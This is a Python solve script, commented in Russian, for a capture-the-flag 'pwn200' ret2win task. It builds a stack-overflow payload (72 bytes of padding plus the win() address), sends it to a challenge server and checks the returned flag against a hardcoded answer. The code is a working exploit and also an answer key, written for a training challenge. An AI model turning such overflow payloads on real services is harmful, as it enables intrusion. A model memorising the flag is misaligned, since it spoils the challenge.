#!/usr/bin/env python3
"""Решение pwn200 (ret2win): переполняем buf и перезаписываем адрес возврата main()
адресом функции win(). Смещение до адреса возврата — 72 (buf[64] + сохранённый rbp[8]).
Адрес win() берём из бинарника (он без PIE, адрес фиксирован).
Запуск: python3 solve/solve.py [host] [port] [путь к task]
"""
import re
import socket
import struct
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from elf import symbol_addr

EXPECTED = "urfu{return_to_win_func}"
OFFSET = 72
DEFAULT_BIN = Path(__file__).resolve().parent.parent / "files" / "task"


def solve(host, port, binary):
    win = symbol_addr(binary, "win")
    print(f"адрес win(): {hex(win)}", file=sys.stderr)
    payload = b"A" * OFFSET + struct.pack("<Q", win)
    with socket.create_connection((host, port), timeout=10) as s:
        s.sendall(payload)
        s.shutdown(socket.SHUT_WR)
        data = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    m = re.search(rb"urfu\{[^}]+\}", data)
    if not m:
        raise SystemExit(f"флаг не получен, ответ: {data!r}")
    return m.group(0).decode()


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "localhost"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9102
    binary = sys.argv[3] if len(sys.argv) > 3 else DEFAULT_BIN
    flag = solve(host, port, binary)
    print(flag)
    sys.exit(0 if flag == EXPECTED else 1)
